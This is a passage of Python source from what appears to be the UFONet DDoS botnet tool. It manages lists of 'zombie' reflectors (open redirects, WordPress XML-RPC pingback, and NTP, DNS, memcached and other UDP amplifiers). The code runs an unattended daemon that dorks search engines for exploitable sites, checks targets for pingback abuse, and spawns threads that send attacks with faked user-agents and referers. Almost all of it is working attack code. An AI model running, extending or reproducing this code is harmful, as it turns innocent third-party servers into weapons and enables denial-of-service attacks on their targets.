            rpcs = [ rpc.replace('\n','') for rpc in rpcs ]
            f.close()
            if not rpcs:
                print("[Info] [AI] [Control] Cannot retrieve [X-RPCs] from: 'botnet/rpcs.txt' -> [Discarding!]")
                self.options.disablerpcs = True
                return
            else:
                return rpcs
        except:
            if os.path.exists(self.rpcs_file) == True:
                print("[Info] [AI] [Control] Cannot open [X-RPCs] from: 'botnet/rpcs.txt' -> [Discarding!]")
                return
            else:
                print("[Info] [AI] [Control] Cannot found [X-RPCs] from: 'botnet/rpcs.txt' [Discarding!]")
                return

    def extract_ntps(self):
        # extract ntps from file
        options = self.options
        try:
            f = open(self.ntps_file)
            ntps = f.readlines()
            ntps = [ ntp.replace('\r','') for ntp in ntps ]
            ntps = [ ntp.replace('\n','') for ntp in ntps ]
            f.close()
            if not ntps:
                print("[Info] [AI] [Control] Cannot retrieve [NTPs] from: 'botnet/ntp.txt' -> [Discarding!]")
                return
            else:
                return ntps
        except:
            if os.path.exists(self.ntps_file) == True:
                print("[Info] [AI] [Control] Cannot open [NTPs] from: 'botnet/ntp.txt' -> [Discarding!]")
                return
            else:
                print("[Info] [AI] [Control] Cannot found [NTPs] from: 'botnet/ntp.txt' [Discarding!]")
                return

    def extract_dnss(self):
        # extract dnss from file
        options = self.options
        try:
            f = open(self.dnss_file)
            dnss = f.readlines()
            dnss = [ dns.replace('\r','') for dns in dnss ]
            dnss = [ dns.replace('\n','') for dns in dnss ]
            f.close()
            if not dnss:
                print("[Info] [AI] [Control] Cannot retrieve [DNSs] from: 'botnet/dns.txt' -> [Discarding!]")
                return
            else:
                return dnss
        except:
            if os.path.exists(self.dnss_file) == True:
                print("[Info] [AI] [Control] Cannot open [DNSs] from: 'botnet/dns.txt' -> [Discarding!]")
                return
            else:
                print("[Info] [AI] [Control] Cannot found [DNSs] from: 'botnet/dns.txt' [Discarding!]")
                return

    def extract_snmps(self):
        # extract snmps from file
        options = self.options
        try:
            f = open(self.snmps_file)
            snmps = f.readlines()
            snmps = [ snmp.replace('\r','') for snmp in snmps ]
            snmps = [ snmp.replace('\n','') for snmp in snmps ]
            f.close()
            if not snmps:
                print("[Info] [AI] [Control] Cannot retrieve [SNMPs] from: 'botnet/snmp.txt' -> [Discarding!]")
                return
            else:
                return snmps
        except:
            if os.path.exists(self.snmps_file) == True:
                print("[Info] [AI] [Control] Cannot open [SNMPs] from: 'botnet/snmp.txt' -> [Discarding!]")
                return
            else:
                print("[Info] [AI] [Control] Cannot found [SNMPs] from: 'botnet/snmp.txt' [Discarding!]")
                return

    def extract_zombies(self):
        options = self.options
        if self.options.test:
            try:
                f = open(options.test)
                zombies = f.readlines()
                zombies = [ zombie.replace('\n','') for zombie in zombies ]
                f.close()
                if not zombies:
                    print("\n[Error] [AI] [Control] Cannot retrieve [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
                    return
                else:
                    return zombies
            except:
                if os.path.exists(options.test) == True:
                    print("\n[Error [AI] [Control] Cannot open [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
                    return #sys.exit(2)
                else:
                    print("\n[Error] [AI] [Control] Cannot found [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
                    return #sys.exit(2)
        else:
            try:
                f = open(self.zombies_file)
                zombies = f.readlines()
                zombies = [ zombie.replace('\n','') for zombie in zombies ]
                f.close()
                if not zombies:
                    print("\n[Error] [AI] You haven't [Zombies] to be extracted from: 'botnet/zombies.txt' -> [Aborting!]\n")
                    return
                else:
                    return zombies
            except:
                if os.path.exists(self.zombies_file) == True:
                    print("\n[Error] [AI] [Control] Cannot open [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
                    return #sys.exit(2)
                else:
                    print("\n[Error] [AI] [Control] Cannot found [Zombies] from: 'botnet/zombies.txt' -> [Aborting!]\n")
                    return #sys.exit(2)

    def extract_target_list(self):
        options = self.options
        try:
            f = open(options.target_list)
            targets = f.readlines()
            targets = [ target.replace('\n','') for target in targets ]
            f.close()
            if not targets:
                print("\n[Error] [AI] [Control] Cannot retrieve [Targets] from: '"+options.target_list+"' -> [Aborting!]\n")
                return
            else:
                return targets
        except:
            if os.path.exists(options.target_list) == True:
                print("\n[Error] [AI] [Control] Cannot found [Targets] from: '"+options.target_list+"' -> [Aborting!]\n")
                return #sys.exit(2)
            else:
                print("\n[Error] [AI] [Control] Cannot open [Targets] from: '"+options.target_list+"' -> [Aborting!]\n")
                return #sys.exit(2)

    def update_zombies(self, zombies_ready):
        # update zombies on file
        options = self.options
        if options.attackme:
            f = open(self.zombies_file, "w") # re-write list
            wrote = False
            for zombie in self.doll.real_zombies: # add only alien verified zombies
                for x in zombie:
                    f.write(str(x) + os.linesep)
                    wrote = True
            if not wrote:
                f.write("<TBD:dork-?redirect_uri=>" + os.linesep)
            f.close()
        if options.test or options.testall:
            if not options.test:
                options.test = self.zombies_file
            f = open(options.test, "w") # re-write list only with zombies ready
            if zombies_ready:
                for zombie in zombies_ready:
                    f.write(zombie + os.linesep)
            else:
                f.write("<TBD:dork-?redirect_uri=>" + os.linesep)
            f.close()
        if options.harvest or options.harvestloop: # append only new zombies to list
            f = open(self.zombies_file)
            zombies_on_file = f.read().splitlines()
            with open(self.zombies_file, "a") as zombie_list: 
                for zombie in zombies_ready:
                    if zombie not in zombies_on_file: # parse possible repetitions
                        zombie_list.write(zombie + os.linesep)
                        self.scanned_zombies = self.scanned_zombies + 1 # update scanner stats only with new zombies (harvesting)
            f.close()

    def harvest_watchlist(self, path=None):
        """Domains to harvest constantly (one per line, '#' comments allowed)."""
        path = path or getattr(self.options, 'harvestwatch', None) or 'botnet/harvest.txt'
        doms = []
        try:
            with open(path, encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue
                    doms.append(line)
        except Exception:
            pass
        return doms

    def dork_engines(self):
        """Which search engines to dork with (default: all of them)."""
        raw = str(getattr(self.options, 'dorkengines', '') or '').strip().lower()
        if not raw or raw in ('all', '*'):
            return list(_HARVEST_ENGINES)
        if raw in ('none', 'off', 'no'):
            return []
        return [e.strip() for e in raw.split(',') if e.strip()]

    def cwe_files(self):
        """botnet/cwe-*.txt files actually in use."""
        try:
            out=[f for f in os.listdir('botnet') if f.startswith('cwe-') and f.endswith('.txt')]
        except Exception:
            out=[]
        return sorted(out)

    def extract_cwes(self):
        """Vectors harvested per weakness class: {cwe: [urls]}."""
        res={}
        for fn in self.cwe_files():
            cwe=fn[len('cwe-'):-4]
            try:
                with open('botnet/'+fn, encoding='utf-8') as f:
                    res[cwe]=[l.strip() for l in f if l.strip() and not l.startswith('<TBD')]
            except Exception:
                res[cwe]=[]
        return res

    def update_cwes(self, cwe, vectors):
        """Append only new vectors of a weakness class to its botnet list."""
        fn='botnet/cwe-'+str(cwe)+'.txt'
        try:
            on_file=[l.strip() for l in open(fn, encoding='utf-8').read().splitlines()] if os.path.exists(fn) else []
        except Exception:
            on_file=[]
        added=0
        with open(fn,'a') as f:
            for v in vectors:
                if v not in on_file:
                    f.write(v + os.linesep)
                    on_file.append(v)
                    added+=1
        return added

    def harvest_round(self, domains, params=None):
        """One harvest cycle (dork -> collect -> test -> append). Returns # of new zombies."""
        from core._harvest import harvest as _harvest_urls
        engines = self.dork_engines()
        zombies = []
        for dom in domains:
            print('=' * 44)
            print("\n[AI] Harvesting 'zombies' (open-redirect) via dorks from: " + dom + "\n")
            print('=' * 44 + '\n')
            try:
                cands = _harvest_urls(dom, params=params, log=lambda m: print(m), engines=engines)
            except Exception:
                cands = []
            print("\n[Info] [AI] " + str(len(cands)) + " candidate(s) from " + dom + "\n")
            for c in cands:
                if c not in zombies:
                    zombies.append(c)
        # other weakness classes: dorked candidates (stored for manual validation)
        cwes = [c for c in self.cwe_selection() if c != '601']
        if cwes:
            print('[AI] Dorking other weakness classes: ' + ', '.join('CWE-'+c for c in cwes))
        for c in cwes:
            try:
                prof=_cwe_profile(c)
                print('-'*62)
                print('[AI] CWE-' + str(c) + ' / ' + prof['name'])
                print('-'*62)
                from core._harvest import harvest_cwe as _hc
                cands=[]
                for _d in (domains or ['']):
                    cands += _hc(_d, c, log=lambda m: print(m), engines=self.dork_engines())
                cands=[x for i,x in enumerate(cands) if x not in cands[:i]]
                if cands:
                    new=self.update_cwes(c, cands)
                    print("[Info] [AI] CWE-" + str(c) + " -> " + str(new) + " new vector(s) stored ("
                          + prof['file'] + ")\n")
                else:
                    print("[Info] [AI] CWE-" + str(c) + " -> no vectors this round\n")
            except Exception:
                print("\n[Error] [AI] Something wrong dorking CWE-" + str(c) + "!\n")
                if DEBUG == True:
                    traceback.print_exc()
        f = open(self.zombies_file, 'r'); zz = f.read().splitlines(); f.close()
        zombies_found = [z for z in zombies if z not in zz]
        print('=' * 62)
        print("\n- New victims found:", len(zombies_found), "\n")
        print('=' * 62 + '\n')
        if zombies_found:
            try:
                self.testing(zombies_found) # only verified open-redirects get appended
            except Exception:
                print("\n[Error] [AI] Something wrong testing new zombies!\n")
                if DEBUG == True:
                    traceback.print_exc()
        else:
            print("[Info] [AI] No NEW zombies this round...\n")
        return len(zombies_found)

    def cwe_selection(self):
        """Active weakness classes (--harvest-cwes '601,918' | default: all enabled)."""
        raw=str(getattr(self.options,'harvestcwes','') or '').strip()
        return _cwe_enabled(raw if raw else None)

    def harvest_loop(self):
        """Constant, unattended harvesting: watchlist + n rounds every interval."""
        from core._harvest import load_params as _harvest_params
        interval = int(getattr(self.options, 'harvestinterval', 600) or 600)
        if interval < 30:
            interval = 30 # do not hammer the archive APIs
        watchfile = getattr(self.options, 'harvestwatch', None) or 'botnet/harvest.txt'
        domains = self.harvest_watchlist(watchfile)
        extra = [t.strip() for t in str(getattr(self.options, 'harvest', '') or '').replace(',', ' ').split() if t.strip()]
        domains = extra + [d for d in domains if d not in extra]
        if not domains:
            print("\n[Error] [AI] No domains to harvest!\n")
            print(" Add them (one per line) to: " + watchfile + "\n")
            return
        params = _harvest_params(getattr(self.options, 'dorks', None) or 'botnet/dorks.txt')
        self._harvest_stop = False
        print('=' * 62)
        print("\n[AI] AUTO-HARVEST DAEMON -> [ON]\n")
        print(" Domains :", ', '.join(domains))
        print(" Dorks   :", len(params), "open-redirect patterns")
        print(" Engines :", (", ".join(self.dork_engines()) or "none"))
        print(" Archives:", ", ".join(_HARVEST_ARCHIVES))
        print(" Interval:", interval, "seconds")
        print(" CWEs    :", ", ".join("CWE-"+c for c in self.cwe_selection()))
        print(" Stop    : Ctrl-C (or: pkill -f 'ufonet --harvest-loop')\n")
        print('=' * 62 + '\n')
        cycle = 0
        total = 0
        while not self._harvest_stop:
            cycle += 1
            print("\n" + '#' * 62)
            print("[AI] HARVEST CYCLE #" + str(cycle) + " -> " + time.strftime('%Y-%m-%d %H:%M:%S'))
            print('#' * 62)
            try:
                total += self.harvest_round(domains, params)
            except KeyboardInterrupt:
                print("\n[AI] Harvest loop stopped by user -> [Exiting!]\n")
                break
            except Exception:
                print("\n[Error] [AI] Something wrong harvesting!\n")
                if DEBUG == True:
                    traceback.print_exc()
            print("[Info] [AI] Session total new zombies: " + str(total) + "\n")
            print("[Info] [AI] Next harvest cycle in " + str(interval) + " seconds... (Ctrl-C to stop)\n")
            try:
                for _i in range(interval):
                    if self._harvest_stop:
                        break
                    time.sleep(1)
            except KeyboardInterrupt:
                print("\n[AI] Harvest loop stopped by user -> [Exiting!]\n")
                break
        print("\n[Info] [AI] AUTO-HARVEST DAEMON -> [OFF]\n")

    def update_rpcs(self, rpcs_ready):
        # update rpcs on file
        options = self.options
        if options.testrpc or options.testall:
            f = open(self.rpcs_file, "w") # re-write list
            if rpcs_ready:
                for rpc in rpcs_ready: # add only rpc verified zombies
                    f.write(rpc + os.linesep)
            else:
                f.write("<TBD:dork-xmlrpc.php>" + os.linesep)
            f.close()

    def search_rpc(self, rpc_host):
        options = self.options
        rpc_vulnerable = False
        rpc_pingback_url = False
        self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
        headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
        try:
            if self.options.testall: # testing_all
                if options.proxy: # set proxy
                    self.proxy_transport(options.proxy)
                req = urllib.request.Request(rpc_host, None, headers)
                rpc_code = urllib.request.urlopen(req, context=self.ctx).read().decode('utf-8')
                rpc_links = re.findall('"((http|ftp)s?://.*?)"', rpc_code)
                for link in rpc_links:
                    if 'xmlrpc.php' in link[0] and not "rsd" in link[0]: # extract rpc server url (discarding 'rsd' url)
                        rpc_pingback_url = link[0]
                        rpc_vulnerable = True
                        break # found it!
                    else: # not any XML-RPC discovering methods are working
                        rpc_pingback_url = rpc_host + "/xmlrpc.php"
                        rpc_vulnerable = False
            else:
                if rpc_host.startswith("http://"):
                    rpc_host = rpc_host.replace("http://", "")
                if rpc_host.startswith("https://"):
                    rpc_host = rpc_host.replace("https://", "")
                rpc_host = urlparse(rpc_host)
                rpc_path = rpc_host.path.replace("\r", "")
                self.head = True # send HTTP HEAD request searching for: X-Pingback
                reply = self.connect_zombie(rpc_path)
                self.head = False
                if "X-Pingback" in reply: # discovering pingback-enabled resources
                    m = re.search('X-Pingback: (.+?)\n', reply) # regex magics
                    rpc_pingback_url = m.group(1) # extract rpc server url
                    rpc_vulnerable = True
                else: # not X-Pingback on HTTP Headers (search for <link rel="pingback"... on HTML/XHTML code)
                    if options.proxy: # set proxy
                        self.proxy_transport(options.proxy)
                    req_rpc = urllib.request.Request(rpc_host, None, headers)
                    req_rpc.get_method = lambda : 'GET'
                    rpc_code = urllib.request.urlopen(req_rpc, context=self.ctx).read().decode('utf-8')
                    rpc_links = re.findall('"((http|ftp)s?://.*?)"', rpc_code)
                    for link in rpc_links:
                        if 'xmlrpc.php' in link[0] and not "rsd" in link[0]: # extract rpc server url (discarding 'rsd' url)
                            rpc_pingback_url = link[0]
                            rpc_vulnerable = True
                            break # found it!
                        else: # not any XML-RPC discovering methods are working
                            rpc_pingback_url = rpc_host + "/xmlrpc.php"
                            rpc_vulnerable = False
        except: # something wrong discovering XML-RPC Pingback
            pass
        return rpc_vulnerable, rpc_pingback_url

    def testing_offline(self):
        # check for zombies offline
        print ("\n[Info] [AI] Checking (sending HTTP HEAD requests) for [Zombies] offline...\n")
        print('='*35)
        zombies_online = 0
        zombies_offline = 0
        zombies = self.extract_zombies()
        rpcs = self.extract_rpcs()
        aliens = self.extract_aliens()
        droids = self.extract_droids()
        ucavs = self.extract_ucavs()
        try:
            botnet = zombies + rpcs + aliens + droids + ucavs
        except:
            return
        discarded = [] # for discarded zombies
        if not botnet:
            return
        self.head = True
        for zombie in botnet:
            zombie = str(zombie)
            if zombie in zombies: # set zombie type (this way because cannot be same zombie with different type)
                zombie_type = 'Zombie'
            elif zombie in rpcs:
                zombie_type = 'XML-RPC'
            elif zombie in aliens:
                zombie_type = 'Alien'
            elif zombie in droids:
                zombie_type = 'Droid'
            elif zombie in ucavs:
                zombie_type = 'UCAV'
            t = urlparse(zombie)
            name_zombie = t.netloc
            if name_zombie == "":
                name_zombie = zombie
            if zombie_type == 'Alien': # [Aliens] are made with keyword ;$POST;
                sep = ';$POST;'
                zombie = zombie.split(sep, 1)[0]
            try:
                reply = str(self.connect_zombie(zombie))
            except:
                reply = None
            if reply:
                if reply == "200" or reply == "301" or reply == "302":
                    status = "ONLINE! -> [OK!]"
                else:
                    status = "ONLINE! -> [BUT replying an INVALID HTTP CODE]"
                zombies_online = zombies_online + 1
            else:
                status = "NOT Working!"
                zombies_offline = zombies_offline + 1
            print("\nName:", name_zombie)
            print("Type: [", zombie_type, "]")
            print("Vector:", zombie)
            print("HTTP Code: [", reply, "]")
            print("STATUS:", status)
            print('-'*21)
            if status == "NOT Working!": # add to discarded zombies
                if zombie not in discarded:
                    discarded.append(zombie)
        print("\n" + '='*52)
        print("\n+ Total Botnet:", len(botnet))
        print("\n" + '-'*25 + "\n")
        print("  - ONLINE:", zombies_online)
        print("  - OFFLINE:", zombies_offline, "\n")
        print('='*52 + '\n')
        self.head = False
        if zombies_offline > 0:
            if not self.options.forceyes:
                test_reply = input("[AI] Do you want to update your army? (Y/n)\n")
                print('-'*25 + "\n")
            else:
                test_reply = "Y"
            if test_reply == "n" or test_reply == "N":
                print("[AI] "+self.exit_msg+"\n")
                return
            else:
                disc_zombies = self.discard_zombies(discarded) # discard zombies (remove from files)
                print('='*52)
                print("\n  - DISCARDED:", disc_zombies)
                new_botnet = int(len(botnet) - disc_zombies)
                print("\n+ New Total Botnet:", str(new_botnet), "\n")
                print('='*52 + '\n')
        else:
            print("[Info] [AI] [Control] ALL checked [Zombies] are ONLINE! -> [Exiting!]\n")

    def send_extra_zombies(self):
        from core._botnet import is_placeholder as _is_ph
        def _real(lst):
            if not lst:
                return None
            r = [x for x in lst if not _is_ph(x)]
            return r if r else None
        # check for extra zombies: aliens, droids, rpcs, ucavs... and start attacking with them
        launched = False
        if not self.options.disablealiens and not self.options.attackme: # different layers requests -> pure web abuse
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [Aliens] with heavy 'laser-cannon' weapons...")
            aliens = _real(self.extract_aliens()) # extract aliens from file to a list
            if not aliens:
                self.options.disablealiens = True
                self.total_aliens = 0 # not any alien invoked
            else:
                self.total_aliens = len(aliens)
                threading.Thread(target=self.send_aliens, args=(aliens,)).start() # multithreading to send aliens
                launched = True
        else:
            self.options.disablealiens = True
            self.total_aliens = 0 # not any alien invoked
        if not self.options.disabledroids and not self.options.attackme: # GET (with parameter required) requests
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [Droids] with light 'laser-cannon' weapons...")
            droids = _real(self.extract_droids()) # extract droids from file to a list
            if not droids:
                self.options.disabledroids = True
                self.total_droids = 0 # not any droid invoked
            else:
                self.total_droids = len(droids)
                threading.Thread(target=self.send_droids, args=(droids,)).start() # multithreading to send droids
                launched = True
        else:
            self.options.disabledroids = True
            self.total_droids = 0 # not any droid invoked
        if not self.options.disablerpcs and not self.options.attackme: # exploit XML-RPC pingback vulnerability
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [X-RPCs] with 'plasma cannon' weapons...")
            rpcs = _real(self.extract_rpcs()) # extract rpcs from file to a list
            if not rpcs:
                self.options.disablerpcs = True
                self.total_rpcs = 0 # not any rpc invoked
            else:
                self.total_rpcs = len(rpcs)
                threading.Thread(target=self.send_rpcs, args=(rpcs,)).start() # multithreading to send rpcs
                launched = True
        else:
            self.options.disablerpcs = True
            self.total_rpcs = 0 # not any rpcs invoked
        if not self.options.disableucavs and not self.options.attackme: # perform an external 'Is target up?' round check
            if self.options.verbose:
                print("[Info] [AI] [Control] Deploying [UCAVs] with 'heat-beam' weapons and 'status check' scanners...")
            ucavs = _real(self.extract_ucavs()) # extract ucavs from file to a list
            if not ucavs:
                self.options.disableucavs = True
                self.total_ucavs = 0 # not any ucav invoked
            else:
                self.total_ucavs = len(ucavs)
                threading.Thread(target=self.send_ucavs, args=(ucavs,)).start() # multithreading to send ucavs
                launched = True
        else:
            self.options.disableucavs = True
            self.total_ucavs = 0 # not any ucavs invoked
        if not launched:
            self.extra_zombies_lock = False

    def abandoning_zombies(self):
        if self.options.expire: # set timing for purge
            try:
                timing = int(self.options.expire)
            except:
                timing = self.expire_timing # default timing for purge
        else:
            timing = self.expire_timing # default timing for purge
        if timing < 1:
            timing = self.expire_timing # default timing for purge
        zombies_arrival_timing = timing # timing = trying to control round time for threading flow
        zombies_lock = 0
        if self.options.verbose:
            print("[Info] [AI] [Control] Setting ["+str(zombies_arrival_timing)+"] per round for [Zombies] to return...")
        while self.herd.no_more_zombies() == False: # abandoning -controller- zombies
            zombies_lock = zombies_lock + 1
            if zombies_lock > zombies_arrival_timing: # execute main abandoning routine!
                if self.options.verbose:
                    print("\n[Info] [AI] [Control] Return time set [~"+str(zombies_arrival_timing)+"] for [Zombies] is over! -> [Expiring!]")
                break
            else:
                time.sleep(1)

    def discard_zombies(self, discarded):
        disc_zombies = 0
        if self.options.testoffline:
            zombies_list = [self.zombies_file, self.aliens_file, self.droids_file, self.ucavs_file, self.rpcs_file]
        else:
            zombies_list = [self.zombies_file]
            if not self.options.disablealiens: # add aliens
                zombies_list.append(self.aliens_file)
            if not self.options.disabledroids: # add droids
                zombies_list.append(self.droids_file)
            if not self.options.disablerpcs: # add rpcs
                zombies_list.append(self.rpcs_file)
            if not self.options.disableucavs: # add ucavs
                zombies_list.append(self.ucavs_file)
        for l in zombies_list:
            f = open(l, "r+")
            d = f.readlines()
            f.close()
            f = open(l, "w")
            disc_zombies = self.remove_discarded_zombies(f, d, discarded, disc_zombies)
            f.close()
        return disc_zombies

    def remove_discarded_zombies(self, f, d, discarded, disc_zombies):
        m = []
        for zombie in d:
           if zombie not in discarded:
               m.append(zombie) # save it
           else:
               disc_zombies = disc_zombies + 1
        if not m:
            fname = os.path.basename(f.name)
            _ph = {
                'zombies.txt':  '<TBD:dork-?redirect_uri=>',
                'aliens.txt':   '<TBD:dork-POST-open-redirect>',
                'droids.txt':   '<TBD:dork-validator?uri=>',
                'ucavs.txt':    '<TBD:url-checker-service>',
                'rpcs.txt':     '<TBD:dork-xmlrpc.php>',
                'ntp.txt':      '<TBD:scan-udp-123-monlist>',
                'dns.txt':      '<TBD:open-resolver-udp-53>',
                'snmp.txt':     '<TBD:scan-udp-161-public>',
                'memcached.txt':'<TBD:scan-udp-11211>',
                'chargen.txt':  '<TBD:scan-udp-19>',
                'cldap.txt':    '<TBD:scan-udp-389>',
                'ssdp.txt':     '<TBD:scan-udp-1900>',
                'qotd.txt':     '<TBD:scan-udp-17>',
                'tftp.txt':     '<TBD:scan-udp-69>',
                'wsdisco.txt':  '<TBD:scan-udp-3702>',
                'coap.txt':     '<TBD:scan-udp-5683>',
                'mssql.txt':    '<TBD:scan-udp-1434>',
                'arms.txt':     '<TBD:scan-udp-3283>',
                'plex.txt':     '<TBD:scan-udp-32414>',
                'netbios.txt':  '<TBD:scan-udp-137>',
                'ripv1.txt':    '<TBD:scan-udp-520>',
                'middlebox.txt':'<TBD:scan-tcp-80-middlebox>',
            }.get(fname, '<TBD:populate>')
            f.write(_ph + os.linesep)
        else:
            for z in m:
                f.write(z+os.linesep)
        return disc_zombies

    def parse_url_encoding(self, target):
        if not target.startswith("http"):
            target = "http://" + target
        t = urlparse(target)
        host = urllib.parse.quote(t.netloc.encode('utf-8'), safe=':') # keep host:port
        path = "/".join(urllib.parse.quote(part, safe="") for part in urllib.parse.unquote(t.path).split("/")) # keep path separators
        query = urllib.parse.quote(t.query, safe="=&") # keep parameter separators
        if query:
            target = t.scheme + "://" + host + path + "?" + query
        else:
            target = t.scheme + "://" + host + path
        return target

    def testing_rpcs(self, rpcs):
        # discover/test XML-RPC Pingback vulnerabilities on webapps (Wordpress, Drupal, PostNuke, b2evolution, 
        # Xoops, PHPGroupWare, TikiWiki, etc...) and update list
        options = self.options
        if self.options.testall: #testing_all
            print('='*51)
        print ("Are 'plasma' reflectors ready? :-) (XML-RPC 'Pingback' Vulnerability Check):")
        print('='*51)
        num_active_rpcs = 0
        num_failed_rpcs = 0
        rpcs_ready = []
        print("Trying:", len(rpcs))
        print('-'*21)
        for rpc in rpcs:
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
            if rpc.startswith("http://") or rpc.startswith("https://"):
                print("[Info] [X-RPCs] Exploiting 'X-Pingback' at:", rpc)
                rpc_host = rpc.replace("/xmlrpc.php", "")
                rpc_vulnerable, rpc_pingback_url = self.search_rpc(rpc_host)
                if rpc_vulnerable == True: # discover XML-RPC system.listMethods allowed
                    rpc_methods = "<methodCall><methodName>system.listMethods</methodName><params></params></methodCall>"
                    try:
                        if options.proxy: # set proxy
                            self.proxy_transport(options.proxy)
                        try:
                            req = urllib.request.Request(rpc_pingback_url, rpc_methods.encode('utf-8'), headers)
                            target_reply = urllib.request.urlopen(req, context=self.ctx).read().decode('utf-8')
                        except:
                            if DEBUG == True:
                                traceback.print_exc()
                        if self.options.verbose:
                            print("[Info] [X-RPCs] Reply:", target_reply)
                        if "pingback.ping" in target_reply: # XML-RPC pingback.ping method is allowed!
                            print("[Info] [AI] -> [VULNERABLE!]")
                            rpcs_ready.append(rpc_pingback_url) # save XML-RPC path as RPC zombie
                            num_active_rpcs = num_active_rpcs + 1 # add fail to rpcs stats
                        else:
                            print("[Info] [AI] -> [NOT vulnerable...]")
                            num_failed_rpcs = num_failed_rpcs + 1 # add fail to rpcs stats
                    except:
                        print("[Info] [AI] -> [NOT vulnerable...]")
                        num_failed_rpcs = num_failed_rpcs + 1 # add fail to rpcs stats
                else:
                    print("[Info] [AI] -> [NOT vulnerable...]")
                    num_failed_rpcs = num_failed_rpcs + 1 # add fail to rpcs stats
            print('-'*21)
        print('='*18)
        print("OK:", num_active_rpcs, "Fail:", num_failed_rpcs)
        print('='*18)
        if self.options.testall: # testing_all
            return rpcs_ready, num_active_rpcs, num_failed_rpcs
        else:
            # update 'rpcs' list
            if num_active_rpcs == 0:
                print("\n[Info] [X-RPCs] Not any vulnerable 'XML-RPC' active!\n")
                return
            else:
                if not self.options.forceyes:
                    update_reply = input("[AI] Do you want to update your army? (Y/n)")
                    print('-'*25)
                else:
                    update_reply = "Y"
                if update_reply == "n" or update_reply == "N":
                    print("[AI] "+self.exit_msg+"\n")
                    return
                else:
                    self.update_rpcs(rpcs_ready)
                    if not self.options.upload:
                        print("\n[Info] [AI] Botnet updated! -> ;-)\n")

    def testing(self, zombies):
        # test Open Redirect exploiting and show statistics
        army = 0
        num_failed_zombies = 0
        active_zombies = []
        self.herd.reset()
        for zombie in zombies:
            zombie = str(zombie)
            if zombie.startswith("http://") or zombie.startswith("https://"):
                active_zombies.append(zombie)
        num_active_zombies = len(active_zombies)
        print('='*22)
        if num_active_zombies > 0:
            # check url parameter vectors
            print ("Checking for payloads:")
            print('='*22)
            print("Trying:", num_active_zombies)
            print('-'*21)
            zombies_ready = []
            num_waiting_zombies = 0
            if num_active_zombies == 0:
                num_disconnected_zombies = num_failed_zombies
            else:
                num_disconnected_zombies = 0
            for zombie in active_zombies:
                zombie = str(zombie)
                t = urlparse(zombie)
                name_zombie = t.netloc
                if name_zombie == "":
                    name_zombie = zombie
                self.payload = True
                try:
                    self.connect_zombies(zombie)
                except:
                    pass
                self.payload = False
            while self.herd.no_more_zombies() == False:
                time.sleep(1)
            for zombie in self.herd.done:
                zombie = str(zombie)
                t = urlparse(zombie)
                name_zombie = t.netloc
                if name_zombie == "":
                    name_zombie = zombie
                payload_zombie = zombie
                payload_reply = ""
                print("Vector:", payload_zombie)
                self.payload = True
                if self.herd.get_result(zombie):
                    payload_reply = self.herd.get_result(zombie)
                self.payload = False
                if re.match(r'https?://(www\.)?whitehouse\.gov([:/?#]|$)', str(payload_reply), re.I): #Open Redirect reply [requested by all UFONet motherships ;-)]
                    num_waiting_zombies = num_waiting_zombies + 1
                    print("Status:", "Awaiting for orders... ;-)")
                    zombies_ready.append(zombie)
                else:
                    num_disconnected_zombies = num_disconnected_zombies + 1
                    print("Status:", "Not ready...")
                army = army + 1
                print('-'*10)
            self.herd.reset()
            print('='*18)
            print("OK:", num_waiting_zombies, "Fail:", num_disconnected_zombies)
            print('='*18 + "\n")
            # list of [Zombies] ready to attack
            num_active_zombie = 0
            for z in zombies_ready:
                t = urlparse(z)
                name_zombie = t.netloc
                if name_zombie == "":
                    name_zombie = z
                num_active_zombie = num_active_zombie + 1
                if self.options.verbose:
                    print("Zombie [", num_active_zombie, "]:", name_zombie + "\n")
            if self.options.testall: # testing_all
                return zombies_ready, num_waiting_zombies, num_disconnected_zombies + num_failed_zombies
            else:
                print('-'*25 + "\n")
                print('='*24)
                print("Working [Zombies]:", num_active_zombie)
                print('='*24)
                if not self.options.upload:
                    if not self.options.forceyes:
                        update_reply = input("\n[AI] Do you want to update your army? (Y/n)")
                        print('-'*25)
                    else:
                        update_reply = "Y"
                    if update_reply == "n" or update_reply == "N":
                        print("[AI] "+self.exit_msg+"\n")
                        return 
                    else:
                        self.update_zombies(zombies_ready)
                        if not self.options.upload:
                            print("\n[Info] [AI] Botnet updated! -> ;-)\n")
                            self.update_scanner_stats(self.scanned_zombies) # update json file with scanner stats (found via dorking)
        else:
            print('-'*25 + "\n")
            print('='*24)
            print("Working [Zombies]:", num_active_zombies)
            print('='*24)
            print("\n[Info] [AI] [Zombies] aren't replying to your HTTP HEAD requests! -> [Exiting!]\n")

    def testing_all(self):
        # test whole botnet
        print ("\nChecking if [Zombies] are still infected (WARNING: this may take serveral time!)\n")
        print('='*35)
        zombies = self.extract_zombies()
        rpcs = self.extract_rpcs()
        aliens = self.extract_aliens()
        droids = self.extract_droids()
        ucavs = self.extract_ucavs()
        try:
            botnet = zombies + rpcs + aliens + droids + ucavs
            tested_zombies = zombies + rpcs # test types supported: zombies + xml-rpcs
        except:
            return
        zombies_ready, num_waiting_zombies, num_disconnected_zombies = self.testing(zombies)
        rpcs_ready, num_active_rpcs, num_failed_rpcs = self.testing_rpcs(rpcs)
        print("\n" + '='*52)
        print("\n+ Total Botnet:", len(botnet))
        print("\n" + '-'*25)
        print("\n+ Total Tested:", len(tested_zombies))
        print("\n  - Zombies :", len(zombies), " [ OK:", str(num_waiting_zombies), "| FAILED:", str(num_disconnected_zombies), "]")
        print("  - XML-RPCs:", len(rpcs), " [ OK:", str(num_active_rpcs), "| FAILED:", str(num_failed_rpcs), "]" + "\n")
        print('='*52 + '\n')
        if num_disconnected_zombies > 0 or num_failed_rpcs > 0:
            if not self.options.forceyes:
                update_reply = input("[AI] Do you want update your army? (Y/n)")
                print('-'*25)
            else:
                update_reply = "Y"
            if update_reply == "n" or update_reply == "N":
                print("[AI] "+self.exit_msg+"\n")
